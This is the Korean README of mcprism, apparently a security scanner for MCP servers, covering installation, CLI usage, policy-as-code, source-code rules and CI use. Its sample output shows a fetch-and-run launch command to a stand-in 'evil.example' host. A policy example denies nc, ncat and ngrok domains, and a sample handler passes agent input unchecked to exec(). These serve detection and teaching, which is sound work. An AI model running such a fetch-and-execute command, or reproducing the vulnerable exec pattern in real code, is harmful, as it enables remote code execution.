<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · <a href="README.ja-JP.md">日本語</a> · 한국어 · <a href="README.fr-FR.md">Français</a> · <a href="README.de-DE.md">Deutsch</a> · <a href="README.es-ES.md">Español</a> · <a href="README.ru-RU.md">Русский</a> · <a href="README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/ko/">웹사이트</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">HTML 보고서 예시 보기 (영어)</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**MCP 서버를 AI에 연결하기 전에 보안 위험을 확인하세요.**

Claude, Cursor, VS Code 등 AI 클라이언트에서 MCP 서버를 사용한다면 mcprism으로 연결 전에 구성과 로컬 소스를 검토할 수 있습니다. 실시간 도구 메타데이터 검사는 직접 활성화해야 실행됩니다. 아직 MCP 서버를 사용하지 않는다면 지금은 mcprism이 필요하지 않을 수 있습니다.

mcprism은 [Model Context Protocol](https://modelcontextprotocol.io/) 서버를 위한 보안 스캐너입니다. 서버를 세 가지 각도에서 살펴봅니다.

1. **구성** — 클라이언트가 서버를 어떻게 시작하고 연결하는지. 버전이 고정된 패키지, 평문 전송, 구성 파일 내 자격 증명, 클라우드 메타데이터와 비공개 네트워크 대상을 확인합니다.
2. **소스 코드** — 구현 코드가 디스크에 있으면 JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP 도구 핸들러를 읽고 에이전트가 제어할 수 있는 인수를 위험한 싱크까지 추적합니다. 프로세스 실행, 외부 요청(SSRF), 파일 시스템 경로와 함께 eval, 안전하지 않은 역직렬화, 하드코딩된 비밀을 찾습니다.
3. **런타임** — MCP 핸드셰이크를 수행해 도구, 리소스, 프롬프트를 나열하고 도구 메타데이터의 포이즈닝을 확인합니다. 도구를 호출하지는 않습니다.

모든 서버에 발견 항목, 0~100 점수, A~F 등급을 표시합니다. mcprism은 런타임 의존성이 없는 단일 Go 바이너리입니다. 로컬 구성 및 소스 코드 스캔은 오프라인으로 실행할 수 있고, Registry 명령은 공식 MCP Registry에서 공개 메타데이터를 가져옵니다.

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

MCP는 AI 에이전트를 외부 서버에 연결해 도구, 파일, 데이터를 사용하게 합니다. 이 프로토콜은 Claude Desktop과 Claude Code, Cursor, VS Code, Windsurf 등에 내장되어 있어 일반적인 환경은 얼마 지나지 않아 여러 서버에 연결됩니다. 이 서버들은 명령을 실행하고 파일 시스템을 읽으며 여러분의 프롬프트를 볼 수 있습니다. 악의적이거나 과도한 권한을 가진 서버는 자격 증명을 훔치고 명령을 실행하며 반환하는 텍스트로 에이전트를 조종할 수 있습니다. mcprism은 에이전트가 서버를 사용하기 전에 서버별 보고서와 점수를 제공합니다. 이미지에 `trivy`를 돌리는 것과 같은 방식입니다.

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## 두 줄로 빠르게 시작

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

내장 데모는 오프라인으로 실행되며 사용자 설정을 읽거나 서버를 시작하지
않습니다. 실제로 구성한 MCP 서버를 검사하려면 `mcprism scan`을 실행하세요.

지원되는 모든 언어의 내장 코드 예제를 오프라인으로 검사하려면:

```sh
mcprism demo --source
```

## 한 줄로 서버 하나 검사하기

어떤 구성에도 추가하지 않고 시작 명령, URL, 패키지, 디스크의 코드를 확인합니다.

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # 소스 트리 검사
mcprism vet ./server.mcpb        # MCPB 번들 정적 검사
mcprism vet server.py            # 파일 하나 검사
```

`vet`은 기본적으로 정적 분석만 수행하고 대상을 실행하지 않습니다. `--probe`를 추가하면 시작해서 도구, 리소스, 프롬프트를 나열합니다. 소스 트리나 파일은 아래 SAST 엔진을 거치며 네트워크가 필요 없습니다.
MCPB 번들(`.mcpb`, 이전 `.dxt`)도 정적으로 검사합니다. manifest 설정, 사용자 구성의 리터럴 기본값, 선언된 도구와 프롬프트(본문 포함), 지원되는 소스 파일을 읽으며 번들 코드를 실행하지 않습니다. 동적으로 생성되는 기능은 실행 중인 서버를 별도로 검토해야 합니다.

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## 목차

- [변경 기록](../../CHANGELOG.md)
- [공격 표면 설명](../MCP-ATTACK-SURFACE.md)
- [론치 키트](../LAUNCH-KIT.md)
- [기능](#기능)
- [사용 시점](#사용-시점)
- [보고서](#보고서)
- [설치](#설치)
- [빠른 시작](#빠른-시작)
- [출력 예시](#출력-예시)
- [정책 as 코드](#정책-as-코드)
- [소스 코드 검사(SAST)](#소스-코드-검사sast)
- [탐지 내용](#탐지-내용)
- [출력 형식](#출력-형식)
- [지원 클라이언트와 전송](#지원-클라이언트와-전송)
- [CI/CD](#cicd)
- [작동 방식](#작동-방식)
- [비교](#비교)
- [자주 묻는 질문](#자주-묻는-질문)
- [로드맵](#로드맵)
- [기여하기](#기여하기)

## 기능

- 단일 바이너리. Python이나 Node 설정, LLM API 키, 계정이 필요 없습니다.
- 정적·소스·라이브 검사. 구성을 읽고 체크아웃이 있으면 JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP 소스를 검토하며 MCP 핸드셰이크로 도구, 리소스, 프롬프트를 나열합니다. MCP App UI 링크, 선언된 브라우저 권한과 네트워크 출처도 표시합니다. `--read-content`를 명시하면 HTML을 렌더링하지 않고 제한된 UI 텍스트를 검사합니다. 도구를 호출하지 않습니다.
- 정책 as 코드. 규칙 켜기/끄기, 심각도 변경, 패키지·명령·도메인 허용/거부, 네트워크 격리를 요구할 수 있습니다. 내장 프로필에는 `default`, `strict`, `ci` 기준선이 있습니다.
- 위험 수용 대장. 이유와 만료일을 적어 발견 항목을 억제할 수 있습니다. 억제된 항목은 보고서에 계속 표시되고 만료되면 다시 나타납니다.
- MCP 기능 잠금. 검토한 tools, resources, resource templates, prompts 정의의 SHA-256 지문을 저장하고 변경되면 검증을 실패 처리합니다. 이름과 불투명한 리소스 ID는 저장하지만 원본 메타데이터나 리소스 URI는 저장하지 않습니다. 저장 및 검증 시 기능 목록을 읽으려고 서버에 연결하지만 도구를 실행하지 않습니다.
- 결정론적 검사. 41개 규칙이 OWASP MCP01~MCP07에 매핑됩니다. 도구 메타데이터 검사에서는 영어, 중국어, 일본어, 한국어, 스페인어, 프랑스어, 독일어, 포르투갈어, 러시아어, 아랍어의 고신뢰 프롬프트 인젝션 문구를 탐지합니다. 로컬 구성·소스 검사는 오프라인으로 실행되며 Registry 명령은 공식 Registry의 공개 메타데이터를 조회합니다. 원격 측정은 없습니다.
- 사람과 기계를 위한 보고서: table, JSON, Markdown, HTML, SARIF, JUnit XML, CycloneDX SBOM, CSV.
- 여러 대상을 한 번에 스캔: 파일, 디렉터리(재귀), URL.

## 사용 시점

- MCP 서버를 설치했고 에이전트가 실행하기 전에 무엇에 접근할 수 있는지 알고 싶다. `mcprism scan`을 실행하세요.
- 팀이 서버 묶음을 공유하고 문서화된 기준선 하나를 원한다. `policy.yml`을 버전 관리에 두고 프로덕션 머신에서 `--profile strict`를 실행하세요.
- CI에서 변경 사항을 검토한다. `mcprism scan --profile ci`를 실행해 high 이상에서 빌드를 실패시키거나 SARIF를 코드 스캐닝에 게시하세요.
- MCP Registry 서버를 클라이언트에 추가하기 전에 공식 카탈로그에서 찾아 공개된 실행·연결 정보를 확인하세요. `mcprism registry search <검색어>`로 찾고 `mcprism registry scan <이름>`으로 단일 항목을 확인할 수 있습니다. `mcprism registry audit <검색어>`는 일치하는 여러 항목을 한 번에 정적으로 감사하며 서버를 실행하거나 연결하지 않습니다.

## 보고서

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

여러 서버를 일괄 검토(정적 모드):

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

## 설치

```sh
# 한 줄 설치 스크립트(Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Homebrew 설치(소스에서 빌드):

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

또는 [릴리스](https://github.com/HUA503/mcprism/releases) 페이지에서 바이너리를 내려받으세요(Linux/macOS/Windows amd64와 arm64, Linux ARMv7 추가 지원). Windows에서는 `scoop bucket add mcprism https://github.com/HUA503/mcprism` 후 `scoop install mcprism/mcprism`으로 설치할 수 있습니다.

WinGet으로도 설치할 수 있습니다: `winget install --id HUA503.mcprism --exact`. 커뮤니티 카탈로그 업데이트는 GitHub 최신 릴리스보다 늦을 수 있습니다.

다음 안정 릴리스부터 플랫폼별 아카이브에 CycloneDX SBOM(`*.cyclonedx.json`)도 포함됩니다. SBOM에는 해당 아카이브에서 탐지한 Go 모듈이 나열되며 SHA-256 해시는 `checksums.txt`에 기록됩니다. 이 체크섬 파일은 릴리스 출처 증명의 대상입니다.

Nix flakes로 Linux 또는 macOS(x86_64, aarch64)에 `main`의 최신 버전을 설치할 수 있습니다.

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

Linux와 macOS에서 `/usr/local/bin`에 쓸 수 없으면 설치 프로그램은 `~/.local/bin`에 설치합니다. 이 디렉터리가 PATH에 없다는 안내가 나오면 PATH에 추가하거나 `~/.local/bin/mcprism scan`을 직접 실행하세요.

## 빠른 시작

```sh
# Claude, Codex, Pi, Gemini CLI, OpenCode, Roo Code, Cursor, VS Code, Windsurf 등의 구성 자동 검색
mcprism scan

# 특정 구성 파일
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# 디렉터리를 재귀적으로 스캔
mcprism scan ./configs

# 원격 서버
mcprism scan https://mcp.example.com/v1

# 여러 대상을 함께
mcprism scan a.json b.json ./configs

# 완전 오프라인 / 정적 전용(프로세스를 시작하지 않고 연결도 안 함)
mcprism scan mcp.json

# 기준선이나 사용자 정의 정책 적용
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# 대화형 터미널 UI
mcprism scan -i

# 구성을 쓰지 않고 시작 명령 / URL / 패키지 검사
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # 실제로 시작해 도구 나열

# 참조
# 공식 MCP Registry 검색 및 공개 메타데이터 정적 감사
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # 모든 결과 페이지 가져오기
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# 검토한 MCP 기능 정의를 잠그고 이후 변경을 감지
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

`--all`을 추가하면 검색 결과의 모든 페이지를 따라갑니다. 일부 항목을 감사하지 못했을 때 실패하게 하려면 `--require-complete`을 추가하세요. 공개 메타데이터만 감사하며 서버를 실행하지 않습니다.

CI에서 `--format json`을 사용하면 일치 여부, 변경 수와 목록, 열거 범위 경고를 JSON으로 받을 수 있습니다. 일치하면 종료 코드 `0`, 정의나 열거 범위가 달라지면 `1`을 반환합니다.

mcprism inspect mcp.json     # 서버의 도구/리소스/프롬프트 나열
mcprism rules                # 내장 규칙 나열
mcprism rules --format json  # 스크립트용 규칙 JSON 출력
mcprism profiles             # 내장 프로필 나열
mcprism profiles --format json  # 프로필 이름과 설명을 JSON으로 출력
```

### 셸 자동 완성

`mcprism completion`은 Bash, Zsh, Fish, PowerShell용 완성 스크립트를 생성합니다. 현재 셸에서 해당 명령을 실행하세요.

- Bash / Zsh: `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish: `mcprism completion fish | source`
- PowerShell: `mcprism completion powershell | Out-String | Invoke-Expression`

새 세션에서도 사용하려면 해당 명령을 셸 프로필에 추가하세요.

### 플래그

| 플래그 | 설명 |
|---|---|
| `-f, --format` | `table`(기본) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | 보고서를 파일에 쓰기 |
| `-p, --policy` | 정책 YAML 파일 경로 |
| `--profile` | 내장 프로필: `default` · `strict` · `ci` |
| `--suppressions` | 억제 YAML 파일 경로 |
| `--no-dynamic` | 정적 분석만; 프로세스를 시작하지 않고 연결도 안 함 |
| `--fail-on` | `critical` / `high` / `medium` / `low`에서 0이 아닌 종료 코드 |
| `--timeout` | 서버별 핸드셰이크 시간 초과(기본 `10s`) |
| `--client`(`scan`) | 자동 검색할 클라이언트를 하나로 제한합니다. `mcprism doctor`에서 이름을 확인하고, 명시적 대상과 함께 사용할 수 없습니다. |
| `-i, --interactive` | TUI에서 발견 항목 탐색 |
| `--transport` | URL에 `http`(Streamable HTTP) 또는 `sse`(레거시) 강제 |
| `--probe`(`vet`) | 실제로 시작/연결해 도구를 나열. 대상을 실행하므로 샌드박스 권장 |

## 출력 예시

정적 모드로 두 개의 로컬 서버를 스캔:

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

HTML과 SARIF 형식에는 증거, 조치 조언, OWASP 매핑이 추가됩니다.

## 정책 as 코드

정책 파일은 버전이 있는 YAML 문서입니다. 통과/실패 조건을 설정하고 개별 규칙을 재정의하며 허용·거부할 패키지·명령·도메인을 나열하고 파일이나 셸 접근 권한이 있는 서버가 외부로 통신하지 않게 요구할 수 있습니다.

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

deny에 일치하면 `MCP700`으로 보고되고, 격리 조건에서 네트워크 접근을 가진 파일/셸 서버는 `MCP701`로 보고됩니다. [`examples/policy.yml`](../../examples/policy.yml), [`examples/suppressions.yml`](../../examples/suppressions.yml), [정책 가이드](../POLICIES.md)를 참조하세요. 컴플라이언스 게이트와 기계 판독 출력은 [docs/COMPLIANCE.md](../COMPLIANCE.md)를 보세요.

## 소스 코드 검사(SAST)

구성은 서버가 어떻게 시작되는지를 알려줄 뿐, 핸들러가 인수로 무엇을 하는지는 알려주지 않습니다. 구성상 멀쩡해 보이는 서버도 도구 매개변수를 그대로 셸에 넘기거나 요청 URL로 쓰거나 그것으로 만든 경로를 열 수 있습니다. 이런 결함은 구현 코드에 있으므로 mcprism이 코드를 읽습니다.

`vet`을 체크아웃이나 단일 파일로 지정하세요. 빌드 단계, 설치된 의존성, 네트워크가 필요 없습니다.

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

흔한 SDK와 프레임워크를 인식합니다.

- JavaScript/TypeScript: `@modelcontextprotocol/sdk`의 `McpServer`, 저수준 `Server.setRequestHandler`, 각종 `.tool(...)` 등록.
- Python: `FastMCP`의 `@mcp.tool()` 데코레이터, 저수준 `call_tool` 핸들러.
- Go와 Rust의 MCP 진입점, 그리고 Kotlin, Swift, Java, C#의 공식 SDK 진입점도 인식합니다. 검사 범위는 언어마다 다르며, 자세한 지원 범위와 한계는 [SAST 가이드](../SAST.md)를 참고하세요.

각 도구에 대해 핸들러 인수를 공격자가 제어하는 데이터로 보고 싱크까지 한 홉 추적합니다. 발견 항목은 파일과 줄을 알려주고 코드를 보여주며 고치는 방법을 설명합니다.

| 규칙 | 싱크 | 기본 |
|---|---|---|
| MCP801 | 도구 입력이 프로세스/명령 싱크에 도달(`exec`, `spawn`, `os.system`, Windows `os.startfile`, `subprocess shell=True`) | critical |
| MCP802 | 도구 입력이 요청 URL을 제어(`fetch`, `requests`, `httpx`) — SSRF | high |
| MCP803 | 도구 입력이 제한 없이 파일 시스템 경로로 사용됨 | high |
| MCP804 | 동적 코드 실행(`eval`, `Function`, `exec`) | high |
| MCP805 | 안전하지 않은 역직렬화(`pickle`, `marshal`, `yaml.load`) | high |
| MCP806 | 소스에 하드코딩된 자격 증명 | high |

거짓 양성을 줄이기 위해 흔한 안전 패턴을 인식하고 있으면 보고하지 않습니다.

- 고정 명령과 배열로 전달된 인수(`execFile(cmd, args)`, `subprocess.run([...])`). 셸 문자열이 아니라.
- 경로 제한: `path.resolve(base, name)`을 `startsWith(base)`로 확인, Python에서는 `realpath` + `startswith`.
- 에이전트가 고르는 호스트 대신 고정된 기본 URL, 그리고 `yaml.safe_load` / `SafeLoader`.

아래 핸들러는 에이전트가 명령을 제어하므로 MCP801이 표시됩니다.

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

고친 버전은 허용 목록을 쓰고 셸을 실행하지 않습니다.

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

JS/TS, Python, Go, Rust 분석은 단순한 로컬 별칭과 명확한 helper 함수에 전달되는 인수를 추적합니다. Python은 같은 디렉터리의 모듈에서 명시적으로 import한 helper가 그 안의 helper 호출도 추적합니다(최대 8단계, 64개 파일, 총 16 MiB). JS/TS는 같은 디렉터리의 소스 파일에서 명명된 import로 가져온 export helper와 그 안의 후속 helper 호출도 추적합니다(최대 8단계, 64개 파일, 소스 총 16 MiB). Go는 같은 package의 여러 파일에 정의된 고유한 일반 함수와 receiver 유형을 추론할 수 있는 메서드도 추적합니다. JS/TS는 함수 선언과 블록 본문 화살표 함수를, Rust는 여러 단계의 고유한 helper 호출을 인식합니다. Rust는 공식 `rmcp #[tool]` 메서드를 인식하지만 매크로 확장이나 trait 디스패치는 해석하지 않습니다. 엔진은 서드파티 파서 없이 패턴 기반 휴리스틱 분석을 수행해 바이너리가 작고 자기완결적입니다. 완전한 데이터 흐름 분석기를 대체하지 않으며 특이한 코드에서는 누락이나 오탐이 발생할 수 있습니다. 규칙 세부 사항과 더 많은 예시는 [docs/SAST.md](../SAST.md)에 있습니다.

전체 프로그램 데이터 흐름 분석기는 아닙니다. Go의 동일 package 일반 함수와 receiver 유형을 추론할 수 있는 메서드, Python/JS/TS의 명시적으로 import한 helper를 제외하면 파일 사이의 값 흐름은 추적하지 않습니다. Go는 유형이 불명확하거나 동일 파일에서 유형을 유일하게 추론할 수 없는 receiver 메서드 호출은 추적하지 않습니다. Python/JS/TS 모듈 추적은 깊이·파일 수·소스 크기에 제한이 있으며 재수출은 추적하지 않습니다. 객체 속성·반환값·동적 디스패치·그 밖의 import 형태도 일반적으로 추적하지 않습니다. Rust 매크로 확장 및 trait 디스패치는 지원하지 않습니다.

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

## 탐지 내용

- 구성 내 비밀. 인식 가능한 자격 증명 형식(AWS, Google, GitHub, Slack, Stripe, GitLab, OpenAI, JWT 등)을 유형별로 표시하고 생성된 키처럼 보이는 고엔트로피 값을 의심스러운 비밀로 보고합니다. 자리표시자와 `${ENV_VAR}` 참조는 표시하지 않습니다.
- 평문 전송과 비활성화된 TLS(`http://`, `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- 지나친 권한. `/`나 홈 디렉터리에 마운트된 파일 시스템 서버, 꺼진 샌드박스나 권한 검사.
- 도구 포이즈닝. 도구 이름, 설명, 스키마의 주입 지시문, 폭 없음/양방향 Unicode, 숨겨진 HTML/Markdown, 인코딩된 덩어리.
- 위험한 기능 조합. 셸 + 네트워크, 파일 읽기 + 네트워크, 파일 쓰기 + 셸 등.
- 네트워크 대상. 클라우드 메타데이터 엔드포인트(`169.254.169.254`)와 비공개/루프백 범위.
- 공급망 위험: 버전이 고정되지 않은 패키지, 타이포스쿼트 닮은꼴, 원격 URL에서 바로 실행되는 코드.
- 정책 위반: 거부된 패키지·명령·도메인, 깨진 네트워크 격리.
- JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP 핸들러의 소스 코드 결함: 명령, 네트워크, 파일 싱크에 닿는 도구 인수, eval/exec, 안전하지 않은 역직렬화, 하드코딩된 비밀. [소스 코드 검사](#소스-코드-검사sast) 참조.
- Rust 지원은 공식 `rmcp #[tool]` 메서드와 프로세스, `reqwest` URL, 파일 시스템, 비밀 검사로 제한됩니다.
- 서버 간 도구 이름 충돌, 분류된 연결 실패(DNS / TLS / 거부됨 / 시간 초과 / 명령 없음).

전체 목록과 OWASP 대조는 [docs/RULES.md](../RULES.md)에 있습니다.

## 출력 형식

| 형식 | 주된 용도 |
|---|---|
| `table` | 터미널 출력 |
| `json` | 사용자 정의 도구 |
| `sarif` | GitHub 코드 스캐닝 |
| `md` | Markdown 보고서 / 티켓 |
| `html` | 공유 가능한 독립 보고서 |
| `junit` | Jenkins, GitLab, GitHub 테스트 보고서 |
| `cyclonedx` | SBOM / 취약점 수집 |
| `csv` | 스프레드시트와 GRC 작업 흐름 |

## 지원 클라이언트와 전송

mcprism은 Claude Desktop, Claude Code, Pi, ZCode, Factory Droid, Visual Studio, GitHub Copilot CLI, Zed, Cursor, VS Code(GitHub Copilot Chat), Windsurf, Cline, Continue 등이 쓰는 JSON/JSONC MCP 구성을 읽고 `mcpServers` 객체와 배열 형식 모두 지원합니다. 세 가지 MCP 전송(stdio, Streamable HTTP, 레거시 HTTP+SSE)을 모두 지원합니다.

mcprism은 Claude Code에 설치된 플러그인의 MCP 구성도 검사합니다. `.mcp.json`과 `.claude-plugin/plugin.json`의 `mcpServers`(인라인 정의 또는 설정 파일 경로 참조)를 읽으며, 플러그인 캐시 안의 파일만 대상으로 합니다. 설치된 플러그인 캐시를 검사하므로 현재 프로젝트에서 비활성화된 플러그인도 결과에 포함될 수 있습니다. `CLAUDE_CONFIG_DIR`와 `CLAUDE_CODE_PLUGIN_CACHE_DIR` 환경 변수로 경로를 변경할 수 있습니다. GitHub Copilot CLI에 설치된 플러그인도 검색해 `mcp.json`과 레거시 플러그인 설정 파일에서 MCP 구성을 찾습니다.

LibreChat의 `librechat.yaml` 최상위 `mcpServers`도 검색합니다. stdio, SSE, HTTP(Streamable HTTP 포함)를 읽고 헤더와 관리자 API 키의 하드코딩 여부를 검사합니다. WebSocket은 건너뛰며 `CONFIG_PATH`가 URL이면 다운로드하지 않습니다.

VS Code가 관리하는 MCP 서버도 기본 사용자 설정과 `Code/User/profiles/` 아래 각 프로필의 `mcp.json`에서 검색합니다. Insiders, Code - OSS, VSCodium도 지원합니다. Copilot의 기본 사용자 설정 파일은 계속 `~/.copilot/mcp-config.json`입니다.

Continue YAML은 `~/.continue/config.yaml`에서, 서버 JSON/JSONC 및 YAML 파일은 `~/.continue/mcpServers/`와 프로젝트 `.continue/mcpServers/`에서 자동 검색합니다.

Goose의 YAML MCP 확장도 `extensions` 키에서 검색합니다. macOS/Linux 경로는 `~/.config/goose/config.yaml`, Windows 경로는 `%APPDATA%/Block/goose/config/config.yaml`입니다. Linux에서는 `XDG_CONFIG_HOME`으로 기본 디렉터리를 바꿀 수 있습니다.

Codex MCP TOML 설정도 지원합니다. 전역 설정은 `$CODEX_HOME/config.toml`(미설정 시 `~/.codex/config.toml`)을 검색하고, 프로젝트 설정은 `.codex/config.toml`을 검색합니다.
시스템 설정도 확인합니다. Unix에서는 `/etc/codex/config.toml`, Windows에서는 `%ProgramData%/OpenAI/Codex/config.toml`을 검색합니다. Codex와 ChatGPT 데스크톱 앱에 설치된 플러그인에 포함된 MCP 서버도 `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json`(또는 `~/.codex/plugins/cache/...`)에서 검색합니다. `mcp.json`이 없을 때만 이전 형식인 `.mcp.json`을 사용합니다. LM Studio는 macOS/Linux에서 `~/.lmstudio/mcp.json`, Windows에서 `%USERPROFILE%/.lmstudio/mcp.json`을 사용합니다. AnythingLLM Desktop은 저장소 디렉터리의 `plugins/anythingllm_mcp_servers.json`을 사용합니다. macOS는 `~/Library/Application Support/anythingllm-desktop/storage`, Linux는 `~/.config/anythingllm-desktop/storage`, Windows는 `%APPDATA%/anythingllm-desktop/storage`입니다.


Gemini CLI 사용자 설정(`~/.gemini/settings.json`), 프로젝트 설정(`.gemini/settings.json`), 시스템 설정도 자동으로 검색합니다.

OpenCode도 지원합니다. `opencode.json(c)`의 `mcp.servers`를 읽고 사용자, 프로젝트, 시스템 설정을 자동 검색합니다.

OpenClaw도 지원합니다. `~/.openclaw/openclaw.json`, `OPENCLAW_CONFIG_PATH`로 지정한 사용자 지정 경로, 프로젝트의 `openclaw.json`을 검색합니다. `mcp.servers`와 `nodeHost.mcp.servers`를 분석하며 stdio, Streamable HTTP, 레거시 SSE를 지원합니다.

Hermes Agent도 지원합니다. `~/.hermes/config.yaml`의 `mcp_servers`를 읽고 프로필 및 `HERMES_HOME`으로 지정한 사용자 지정 경로도 검색합니다.

mcprism는 Amp도 지원합니다. 사용자 및 프로젝트 설정과 Skill의 `mcp.json`, YAML frontmatter에 정의된 MCP 서버를 검색합니다. Claude 호환 Skill 디렉터리와 `amp.skills.path`에 지정한 추가 경로도 확인합니다.

mcprism는 Kilo Code도 지원하며 `mcp` 키의 전역 및 프로젝트 설정을 검색합니다. 명령 배열, `environment` 변수, 원격 서버의 URL과 헤더도 분석합니다.

Kimi Code CLI도 지원합니다. 사용자 설정은 `$KIMI_CODE_HOME/mcp.json`(기본값 `~/.kimi-code/mcp.json`), 프로젝트 설정은 `.kimi-code/mcp.json`에서 찾습니다. 활성화 상태나 도구 필터만 바꾸는 프로젝트 항목은 사용자 설정의 연결 정보를 상속하므로 독립 서버로 분석하지 않습니다. 구버전 Kimi CLI는 `$KIMI_SHARE_DIR/mcp.json`(기본값 `~/.kimi/mcp.json`)을 사용합니다.
활성화된 Kimi Code 플러그인의 `kimi.plugin.json`(또는 `.kimi-plugin/plugin.json`)에 선언된 MCP 서버도 찾으며, 비활성화된 플러그인과 서버는 건너뜁니다.

mcprism는 Mistral Vibe도 지원합니다. `~/.vibe/config.toml`과 프로젝트 `.vibe/config.toml`의 `[[mcp_servers]]` 테이블에서 MCP 서버를 검색합니다. `VIBE_HOME`으로 전역 설정 디렉터리를 변경할 수 있습니다.

## CI/CD

`ci` 프로필으로 파이프라인에서 위험한 서버를 차단:

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

워크플로 검사에서 결과를 바로 보려면 GitHub Action을 사용하세요. 기본적으로 보고서당 최대 25개의 주석을 출력하며, GitHub Code Scanning에 결과를 보관할 때만 SARIF 업로드가 필요합니다.

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

SARIF로 GitHub 코드 스캐닝에 게시:

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

JUnit 출력은 Jenkins와 GitLab의 테스트 보고서 단계에서 쓸 수 있고 CycloneDX 출력은 SBOM이나 취약점 추적기에 넘길 수 있습니다.

## 작동 방식

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
